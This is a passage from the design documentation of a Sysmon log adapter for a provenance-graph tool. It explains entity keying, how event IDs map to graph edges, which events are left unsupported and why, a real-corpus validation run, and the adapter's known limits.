count is a **lower bound** on records lost: a chunk-level failure yields one
error for a whole chunk that may have held many records. A file that cannot be opened at all is refused
before anything is read. `--strict` makes any unreadable record fail the build.

Windows programs number their events independently, so a record counts as Sysmon's only
if `System/Provider` names `Microsoft-Windows-Sysmon`, in any case. A record of another
program is unsupported, never malformed, whatever its number: its event 1 is no process
creation. A record that names no program is taken for Sysmon's. Windows always names one.

Two inputs are refused, strict or not, and nothing is written, since an empty graph would
take the place of a sound snapshot:

- **A file that has readable records and none of them Sysmon's,** also beside a good file.
  The message names the file and up to ten of the programs.
- **Inputs of which damage leaves no event.** No record gave an event, and at least one was
  unreadable or malformed. This is judged over all the files together. The message gives
  the number of damaged records and what was wrong with the first.

A damaged log that still gives one event is built, and the damage counted. A file of no
records builds an empty graph with its fidelity declared, and so does a sound log that holds
only event IDs the adapter does not map.

Fields are addressed by JSON pointer. The reader pins
`separate_json_attributes(true)`, which is required: with attributes merged,
`EventID` becomes an object (`{"#text": n}`) and not a number. `EventID` is read
only as a bare number, so a merged-attribute export is refused, every record of
it becoming `Malformed`, and not read in a second shape.

### D.3 Identity

| Kind | Key |
|---|---|
| `Process` | `ProcessGuid` |
| `Process`, all-zero GUID | the machine, the event time, the record number, whether it is the parent, and the pid |
| `File` | the machine and the path, both ASCII-lowercased |
| `User` | the machine and the account name, both ASCII-lowercased |
| `NetworkEndpoint` | the machine, address and port; without the port if it is absent or unusable |

`ProcessGuid` is a unique process key, so unlike auditd (§12.3) a process id here
is not synthesised from a pid and a guess about reuse.

**The one exception is the all-zero GUID,** which Sysmon writes for a process it
cannot identify, most often a parent. It names nobody, so taking it as a key would
join every such process of every machine: the real file has two, pids 836 and 1216.
Each is a node of its own, severed on both sides, because what started it and what
else it did may be in the log under the GUID it really has.

**The machine is `System/Computer`,** the one that recorded the event. A log can be
forwarded from several, and a path, an account or a peer address means something else
on each, so joining them would explain one machine's activity by another's. An endpoint
is included because a peer that two machines both spoke to would otherwise carry one's
`Connect` to the other's `Accept`. The machine is always part of the key, so that an id
does not depend on what else was read. Its name is shown as first spelled. A record
without one is keyed by name alone, and one whose name is longer than 255 bytes or
holds a control character is treated so too, and counted as a dropped value.

Files and users have no id in the source and are keyed by name. Windows paths are
case-insensitive, so the fold is deliberate. It is in the key alone, so a path spelled in
two cases is one file, and the two spellings can still conflict (D.8, limit 5).

An endpoint with no usable port is the one weak key. It is recorded as weakly
keyed instead of being passed off as the full key, because every port of that
address merges into one node. **The spec's claim that this adapter has zero
weakly keyed entities does not hold as stated.** It holds for processes only:
a process is keyed by its GUID, or on its own where that is all zeros, so none
merges with another. An endpoint can be weakly keyed.

### D.4 The mapping

| Event | Edge | Direction |
|---|---|---|
| 1, process create | `Spawn`, `Exec`, `RunsAs` | parent to child; image `File` to child; `User` to child |
| 3, network connection, `Initiated=true` | `Connect` | process to the destination endpoint |
| 3, network connection, `Initiated=false` | `Accept` | source endpoint to process, or for UDP the destination endpoint |
| 11, file create | `Create` | process to file |

One event-1 record is three edges, so `events seen` in the build report counts
events and not records.

Event 3 models the **peer**, never the local socket. An outbound connection
keys its endpoint on `DestinationIp` and `DestinationPort`. An inbound TCP one is
keyed on `SourceIp` and `SourcePort`, and an inbound UDP one on the `Destination*`
fields again: Sysmon writes the receiver's own end as the source of a datagram, or
the group or broadcast address it was sent to (D.8, limit 2). A record whose
`Protocol` is neither is read as TCP. A record whose `Initiated`
is missing or is neither `true` nor `false` is refused as `Malformed`, since the
direction is unknown and none is guessed.

Required fields are checked before any counter moves, so a record refused for a
**missing required field** never also bumps one. An event time is `UtcTime`; if that is absent or unusable,
`TimeCreated/SystemTime` stands in and the record is counted as **assumed**. A
`UtcTime` that is present and unusable is also a dropped value. That is the one
exception to the sentence above: `values_dropped` counts values read and not
convertible, so a record refused because *both* `UtcTime` and `SystemTime` are
unusable has already counted the dropped value before it is refused. A numeric field
that cannot be converted (`ProcessId`, `ParentProcessId`, a port) is a dropped
value and the node is kept without it.

### D.5 Declared unsupported, and why

An event ID the adapter does not map is counted `unsupported` and named in the
report by ID; none is silently skipped. **Every ID below is deliberate, and each
has its own reason.**

Event 2 (file creation time changed) was in neither list until `sysmon-0.5`: not
mapped, and not declared here either, which this appendix's own promise did not
allow. It is now read as `ChangeAttributes`, the kind CDM's
`EVENT_MODIFY_FILE_ATTRIBUTES` and auditd's `utimes` give. Windows has no
signal, and Sysmon reports no change of a file's mode or owner, so the times are
the one act of the three it can report -- and the reason it reports them is that
a program setting a file's creation time back is hiding when the file arrived.

- **Events 23 and 26 (file delete) are cut from this branch, and
  `EdgeKind::Delete` is never emitted by this adapter.** This is a scope
  reduction. The field names of those events are unconfirmed: the only source
  was a community fork of the Sysmon manifest, not Microsoft's schema. A wrong
  JSON pointer here reads `None` forever and fires no counter, so a guess would
  fail silently, and a test written from the same guess would pass and catch
  nothing. Neither ID appears anywhere in the 60 inventoried corpus files, so
  the names could be neither read nor checked. They return when a real record
  makes them readable.
- **Event 5 (process terminate).** The model's `Event` is an edge. A process
  ending is a fact about a process's lifetime, and there is no edge to carry it.
  It does not move any node's `last_ts`: a node has no mutable state to move.
- **Events 12, 13 and 14 (registry).** There is no `Registry` node kind.
  (Events 12 and 13 are the bulk of the one real file, 34 of its 37 unsupported
  records.)
- **Events 17 and 18 (named pipes).** The only pipe edges are `PipeWrite` and
  `PipeRead`, and both assert the direction of data flow. Sysmon's 17 is *Pipe
  Created* and 18 is *Pipe Connected*; neither is a read or a write, and there
  is no `(Process, Pipe)` creation edge. Mapping creation onto `PipeWrite` would
  assert flow the record does not report.
- **Events 19, 20 and 21 (WMI).** No node kind fits a WMI filter, consumer or
  binding.
- **Event 22 (DNS query).** A name resolution is not a connection. Forcing it
  onto `Connect` would make a lookup indistinguishable from a socket.
- **Events 7, 8 and 10 (image load, remote thread, process access).** Real, and
  representable in principle. Deferred, to keep the adapter to one reviewable
  shape. Event 10 appears in the real run, three times.

### D.6 Running it

    aetia build path/to/Sysmon.evtx --source sysmon -o sysmon.aetia

Several files may be named; they are read in the order given. Their record
ordinals do **not** run on continuously, unlike CDM: each `source_offset` is the
file's own `EventRecordID`, which restarts in every file, so the input manifest
cannot resolve it back to a file. `--follow` is refused, since the
reader is not a tail. `--schema` is refused, since an EVTX file is not an Avro
datum stream. `--limit` is refused rather than ignored, because a cap that is
accepted and not applied would let a caller believe the build was bounded.
`--strict` fails on any unreadable record.

The summary is the drop-accounting report, read the same way as the other two
(§5). Its `unsupported:` line names each unsupported event ID with its count.
The snapshot's source is `sysmon`, its adapter version `sysmon-0.5`, and the
fidelity line is declared, so a zero on it is a measurement and not a gap in
what was reported. The `severed nodes` and `unattributable drops` figures are
different: no drop is attributed to an entity (the `touched` list is always empty,
which the `Source` contract permits), so `unattributable drops` is always zero, and
`severed nodes` counts only the processes the log gives an all-zero GUID. Neither is
evidence that no edge was lost.

### D.7 The real run

[`sysmon-run.md`](sysmon-run.md) has the figures. In short: one file, 50
records, 22 nodes and 29 edges, nothing dropped, malformed or unreadable, 37
records unsupported by declaration, fidelity zero on every axis. It confirms the
event-11 `TargetFilename` field name and the event-1 field names against real
records. Built again with adapter version `sysmon-0.2` it has 23 nodes, because two
unidentified parents are no longer one.

It does **not** give recall or precision, because the corpus has technique
names and no ground-truth entity labels, and it does **not** close the "second
dataset family" roadmap item for the same reason. What it validates is parsing
and mapping against a real corpus.

### Known limits of this adapter

None of these is a defect. All of them would mislead a reader if left unsaid.

1. **A wrong `SourcePort` field name on the `Accept` path fails silently, and
   a wrong `SourceIp` fails loudly.** The port lookup returns `None` for an
   absent key, so there is no drop and no refusal: the endpoint keys on address
   alone, every port of that peer merges into one node, and the edge still
   emits with the right direction. The only signal is an unexpectedly high
   `weakly_keyed_entities`, and that cannot be told apart from a port that was
   genuinely absent. A wrong `SourceIp` is a *required* field, so it is refused
   as `Malformed`. The two directions fail in opposite ways.
2. **Which end of an inbound connection is the peer was measured on one version
   of Windows.** Three Windows Server 2022 machines that spoke to each other gave
   the peer as `Source*` in every inbound TCP record and as `Destination*` in every
   inbound UDP one. Up to adapter version `sysmon-0.2` both were read from
   `Source*`, so what sent a datagram was given as the receiver itself or as a
   group address.
3. **The `TimeCreated/SystemTime` fallback has never fired on real data.** Every
   real record carried a usable `UtcTime`.
4. **The local side of a connection is discarded by design,** including an inbound
   listening port. This is a modelling choice, that the adapter models the peer
   and not the local socket. It is **not** a dropped value: `values_dropped`
   counts values the adapter read and could not convert, and the local side is
   never read.
5. **A program's path spelled in two cases is an attribute conflict.** Event 1 gave one parent as
   `C:\Users\Public\test.tmp` and event 11 gave the same process as
   `c:\Users\Public\test.tmp`. The key folds case and an attribute does not, so the one
   read first, here event 11's, is kept and the other is counted. A file's own path
   is not (§4), and `path:` finds the file by either (§7). The real run has one such conflict. It had a
   second, a pid, which was two parents with an all-zero GUID merged into one (D.3).
6. **The reader is tested over files this project wrote.** No real `.evtx` may be
   committed (D.1), so the tests share this project's reading of the format. Its
   behaviour on a real file rests on one run.
7. **Delete is not emitted at all** (D.5). A graph from this adapter has no
   record of a file being removed, so an absent `Delete` edge is not evidence a
   file survived.
8. **The mapped IDs are three of the many Sysmon writes.** The 37 unsupported
   records of the real file are 74% of its records. A graph built from this
   adapter is the process, file-create and network subset of what happened,
   and says so in its `unsupported:` line.
9. **The severance figures say nothing of what was dropped.** No drop is attributed to
   an entity, so `unattributable drops` reads 0 on every Sysmon snapshot and `severed
   nodes` counts only processes with an all-zero GUID. They must not be read as evidence
   that no edge was lost; 37 of the real run's 50 records were unsupported.
10. **Record numbers repeat between the machines of a forwarded log.** Each keeps the
    number its own machine gave it, so a `source_offset` needs the host beside it. Such a
    log holds every value as text, the event and record numbers included. Up to adapter
    version `sysmon-0.2` those two had to be numbers, so every record was malformed.
